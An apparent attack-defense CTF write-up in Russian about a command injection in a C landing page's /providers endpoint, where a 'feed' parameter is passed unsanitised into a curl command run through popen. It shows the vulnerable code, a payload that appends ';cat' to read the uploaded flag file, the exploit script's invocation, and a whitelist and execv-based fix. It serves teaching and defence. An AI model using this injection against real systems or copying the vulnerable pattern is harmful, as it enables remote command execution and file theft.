# Уязвимость №3 — командная инъекция на странице `/providers` (RCE в контейнере лендинга)

## Суть

C-лендинг «Провайдеры данных» принимает идентификатор фида и вызывает
внешний метеосервис через `curl`, собирая командную строку конкатенацией.
`services/wind-station/v1/website/src/files.c`:

```c
const char *feed = req_query(r, "feed");
if (feed && *feed && strlen(feed) <= 128 && !strstr(feed, "..")) {
    char cmd[360];
    snprintf(cmd, sizeof(cmd),
             "curl -sS -m 4 https://feeds.windstation.test/%s.json 2>&1", feed);
    ...
    FILE *pp = popen(cmd, "r");
```

Единственная проверка `feed` — длина и запрет подстроки `..`; shell-метасимволы
(`;`, `|`, `&`…) проходят свободно, а `popen` исполняет собранную строку через
`/bin/sh`. Вывод команды возвращается на страницу в блок
`<pre class="pingout">`, то есть stdout попадает прямо в HTML ответа.

Всё это живёт в одном C-контейнере лендинга (порт 8080) — без участия backend
и базы данных. Рядом на том же сервере — `POST /upload/<name>` (кладёт тело в
файл под `WS_UPLOADS`) и `GET /download?name=&receipt=` (единственный легальный
путь чтения, требует случайный 32-символьный receipt, возвращаемый только при
загрузке).

Дом флага: **сам файл**, загруженный чекером. Публичного эндпоинта, который
его отдаёт, нет — поэтому украсть флаг можно только выполнив `cat` изнутри,
то есть через RCE.

## Эксплуатация

1. Публичный flag id содержит имена загруженных файлов: `{"names":["f_xxx", ...]}`.
2. Дёргаем `/providers` с payload, который обрывает `curl` и дописывает `cat`
   файла с флагом (точная форма из эксплойта, URL-кодированная):

   ```
   GET /providers?feed=a;cat /srv/wind-landing/uploads/f_xxx;#
   ```

   Команда, которую увидит шелл:

   ```sh
   curl -sS -m 4 https://feeds.windstation.test/a ; cat /srv/wind-landing/uploads/f_xxx ; #.json 2>&1
   ```

   `#` комментирует хвост `#.json 2>&1`, вывод `cat` уходит в stdout и
   возвращается на страницу.
3. Из HTML извлекается содержимое флага (эксплойт ищет regex вида `TEAM..._`).
   Эксплойт перебирает кандидаты пути: `/srv/wind-landing/uploads`,
   `./uploads`, `uploads`: первый — дефолт `WS_UPLOADS` из Dockerfile, второй
   — фолбэк `./uploads`, который C-сервер использует, если `WS_UPLOADS` не
   задан или пуст (с учётом WORKDIR это тот же каталог).

## Защита

Не подставлять пользовательский ввод в shell-строку. Минимальная заплатка —
белый список символов слагаемого (по образцу `valid_name` из того же файла):

```c
static int valid_slug(const char *s)
{
    if (!*s || strlen(s) > 128) return 0;
    for (const char *p = s; *p; p++)
        if (!isalnum((unsigned char)*p) && *p != '-' && *p != '_')
            return 0;
    return 1;
}
```

Надёжнее — вообще уйти от `popen`: собирать `argv` и запускать `curl` через
`posix_spawn`/`execv` без шелла, а stdout ловить через pipe. Тогда метасимволы
перестают что-либо означать в принципе.

## Эксплойт

`sploits/wind-station/v1/exploit_v3.py`

```sh
cd sploits/wind-station/v1
python3 exploit_v3.py <host> '{"names":["f_xxx"]}'
```
